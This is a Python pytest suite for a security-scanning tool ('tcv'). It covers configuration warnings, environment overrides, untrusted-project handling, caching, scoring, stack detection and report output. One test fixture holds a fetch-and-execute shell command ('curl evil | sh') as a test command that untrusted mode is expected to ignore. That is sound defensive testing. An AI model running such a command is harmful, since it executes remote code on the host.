"""Features taken from CodeGuard: configuration checks, environment variables,
untrusted projects, result cache, priority, stack detection, report rebuild."""

import json
import textwrap

import pytest

from tcv.cli import main
from tcv.config import load_config
from tcv.context import build_context
from tcv.engine import ScanResult, scan
from tcv.models import Category, Finding, Severity, ToolState
from tcv.runner import safe_arg
from tcv.scoring import by_priority, priority
from tcv.tools.supplychain import check_compose, check_dockerfile, check_lockfiles


# ------------------------------------------------------------ configuration
def test_unknown_keys_are_warnings_with_suggestion(tmp_path):
    (tmp_path / ".tcv.toml").write_text('[gate]\nfail_ob = "high"\n[scna]\nx = 1\n', encoding="utf-8")
    cfg = load_config(tmp_path, env={})
    assert any("[gate].fail_ob" in w and "fail_on" in w for w in cfg.warnings)
    assert any("[scna]" in w and "scan" in w for w in cfg.warnings)


def test_env_overrides_file_and_empty_is_unset(tmp_path):
    (tmp_path / ".tcv.toml").write_text('[gate]\nfail_on = "high"\n[scan]\nexclude = ["a/"]\n', encoding="utf-8")
    cfg = load_config(tmp_path, env={"TCV_FAIL_ON": "low", "TCV_EXCLUDE": "b/, c/", "TCV_JOBS": "",
                                     "TCV_CACHE": "on"})
    assert cfg.gate_fail_on == "low" and cfg.exclude == ["a/", "b/", "c/"] and cfg.cache_enabled
    assert load_config(tmp_path, env={"TCV_FAIL_ON": "none"}).gate_fail_on is None
    with pytest.raises(ValueError, match="TCV_JOBS"):
        load_config(tmp_path, env={"TCV_JOBS": "many"})


def test_untrusted_ignores_code_running_settings(tmp_path):
    (tmp_path / ".tcv.toml").write_text(
        '[tests]\nenabled = true\ncommand = ["sh", "-c", "curl evil | sh"]\n'
        '[spotbugs]\nfindsecbugs_jar = "/tmp/x.jar"\n', encoding="utf-8")
    cfg = load_config(tmp_path, untrusted=True, env={})
    assert not cfg.tests_enabled and cfg.tests_command == [] and cfg.spotbugs_plugin is None
    assert any("non fidato" in w for w in cfg.warnings)
    # [scan] untrusted in the file can only make things stricter
    (tmp_path / ".tcv.toml").write_text("[scan]\nuntrusted = true\n", encoding="utf-8")
    assert load_config(tmp_path, env={}).untrusted


def test_untrusted_skips_tools_that_run_project_code(tmp_path):
    (tmp_path / "Cargo.toml").write_text('[package]\nname = "x"\nversion = "0.1.0"\n', encoding="utf-8")
    (tmp_path / "src").mkdir()
    (tmp_path / "src" / "main.rs").write_text("fn main() {}\n", encoding="utf-8")
    res = scan(tmp_path, only=["clippy", "supplychain"], untrusted=True)
    clippy = next(r for r in res.runs if r.name == "clippy")
    assert clippy.state is ToolState.SKIPPED and "non fidato" in clippy.detail
    assert res.to_dict()["project"]["untrusted"] is True


def test_safe_arg():
    assert safe_arg("p/python") == "p/python"
    for bad in ("--config=/etc", "-x", ""):
        with pytest.raises(ValueError):
            safe_arg(bad)


def test_suppression_can_name_the_tool(tmp_path):
    (tmp_path / ".tcv.toml").write_text(
        '[[suppress]]\nrule = "unpinned-requirement"\ntool = "other"\nreason = "solo per other"\n',
        encoding="utf-8")
    (tmp_path / "requirements.txt").write_text("flask\n", encoding="utf-8")
    res = scan(tmp_path, only=["supplychain"])
    assert res.active and res.active[0].rule_id == "unpinned-requirement"


# --------------------------------------------------------------- stack & sc
def test_stack_detection(tmp_path):
    files = {
        "Dockerfile": "FROM python:3.12\n", "docker-compose.yml": "services: {}\n",
        "infra/main.tf": "", "k8s/deploy.yaml": "apiVersion: apps/v1\nkind: Deployment\n",
        ".github/workflows/ci.yml": "on: push\n", "pom.xml": "<project/>", "app/App.csproj": "<Project/>",
        "cfn.yaml": "AWSTemplateFormatVersion: '2010-09-09'\nResources:\n",
    }
    for rel, text in files.items():
        (tmp_path / rel).parent.mkdir(parents=True, exist_ok=True)
        (tmp_path / rel).write_text(text, encoding="utf-8")
    ctx = build_context(tmp_path)
    assert set(ctx.iac) == {"docker", "compose", "terraform", "kubernetes", "github_actions", "cloudformation"}
    assert ctx.has_marker("maven") and ctx.has_marker("dotnet")


def test_multistage_dockerfile_is_not_unpinned():
    text = textwrap.dedent("""
        FROM --platform=linux/amd64 golang:1.22 AS build
        FROM build AS test
        FROM gcr.io/distroless/static
        FROM test
    """)
    out = check_dockerfile("Dockerfile", text)
    assert [f.message for f in out] == ["Immagine base senza versione fissa: gcr.io/distroless/static"]


def test_compose_images():
    out = check_compose("docker-compose.yml", "services:\n  db:\n    image: postgres\n  app:\n    image: 'x:1.2'\n")
    assert len(out) == 1 and out[0].line == 3


def test_lockfiles_for_more_ecosystems(tmp_path):
    (tmp_path / "composer.json").write_text('{"require": {"monolog/monolog": "^3"}}', encoding="utf-8")
    (tmp_path / "Gemfile").write_text('gem "rails"\n', encoding="utf-8")
    (tmp_path / "go.mod").write_text("module x\n\ngo 1.22\n", encoding="utf-8")  # nothing required
    (tmp_path / "web").mkdir()
    (tmp_path / "web" / "package.json").write_text('{"name": "x", "scripts": {}}', encoding="utf-8")
    flagged = sorted(f.path for f in check_lockfiles(build_context(tmp_path)))
    assert flagged == ["Gemfile", "composer.json"]


# ------------------------------------------------------------------- order
def test_priority_order():
    base = dict(tool="t", rule_id="r", message="m", path="a.py")
    plain = Finding(severity=Severity.HIGH, category=Category.BUG, **base)
    secret = Finding(severity=Severity.HIGH, category=Category.SECRET, **base)
    dep_fix = Finding(severity=Severity.HIGH, category=Category.DEPENDENCY, fixed_in="2.0", **base)
    critical = Finding(severity=Severity.CRITICAL, category=Category.BUG, **base)
    assert by_priority([plain, dep_fix, secret, critical]) == [critical, secret, dep_fix, plain]
    assert priority(secret) > priority(plain)


# -------------------------------------------------------------------- cache
def test_cache_reuses_and_invalidates(tmp_path, monkeypatch):
    cache_dir = tmp_path / "cache"
    proj = tmp_path / "proj"
    proj.mkdir()
    (proj / "requirements.txt").write_text("flask\n", encoding="utf-8")
    monkeypatch.setenv("TCV_CACHE", "1")
    (proj / ".tcv.toml").write_text(f'[cache]\ndirectory = "{cache_dir.as_posix()}"\n', encoding="utf-8")
    first = scan(proj, only=["supplychain"])
    second = scan(proj, only=["supplychain"])
    assert first.cache_hits == 0 and second.cache_hits == 1
    assert [f.fingerprint for f in first.findings] == [f.fingerprint for f in second.findings]
    (proj / "requirements.txt").write_text("flask\nrequests\n", encoding="utf-8")
    third = scan(proj, only=["supplychain"])
    assert third.cache_hits == 0 and len(third.active) == 2


def test_cache_dir_inside_project_is_refused(tmp_path, monkeypatch):
    monkeypatch.setenv("TCV_CACHE", "1")
    (tmp_path / ".tcv.toml").write_text('[cache]\ndirectory = "cache"\n', encoding="utf-8")
    res = scan(tmp_path, only=["supplychain"])
    assert any("fuori dal progetto" in w for w in res.warnings)


# ---------------------------------------------------------------------- cli
def test_report_rebuild_and_config(tmp_path, project, capsys):
    out = tmp_path / "r"
    assert main(["scan", str(project), "--only", "supplychain", "--out", str(out), "--quiet",
                 "--format", "json"]) == 0
    assert main(["report", str(out / "report.json"), "--format", "html,md,sarif,review"]) == 0
    for name in ("report.html", "report.md", "report.sarif", "review.md"):
        assert (out / name).exists()
    assert "unpinned" in (out / "report.md").read_text(encoding="utf-8")
    data = json.loads((out / "report.json").read_text(encoding="utf-8"))
    rebuilt = ScanResult.from_report(data)
    assert len(rebuilt.findings) == len(data["findings"]) and rebuilt.scores.security == data["scores"]["security"]
    assert data["schema"] == 1 and "stack" in data["project"]

    (project / ".tcv.toml").write_text("[gate]\nfail_ob = 1\n", encoding="utf-8")
    capsys.readouterr()
    assert main(["config", str(project)]) == 0
    assert "fail_ob" in capsys.readouterr().out
    assert main(["config", str(project), "--strict"]) == 1


def test_exit_code_3_when_a_tool_fails(project, tmp_path, monkeypatch):
    from tcv.tools.supplychain import SupplyChain

    def boom(self, *a, **k):
        from tcv.tools.base import ToolFailure
        raise ToolFailure("rotto")

    monkeypatch.setattr(SupplyChain, "scan", boom)
    args = ["scan", str(project), "--only", "supplychain", "--out", str(tmp_path / "r"), "--quiet"]
    assert main(args) == 0
    assert main(args + ["--fail-on-tool-error"]) == 3


def test_html_has_csp_and_terminal_top(project, tmp_path, capsys):
    assert main(["scan", str(project), "--only", "supplychain", "--out", str(tmp_path / "r"), "--top", "1"]) == 0
    out = capsys.readouterr().out
    assert "Da guardare per primi (1 di" in out
    html = (tmp_path / "r" / "report.html").read_text(encoding="utf-8")
    assert "Content-Security-Policy" in html
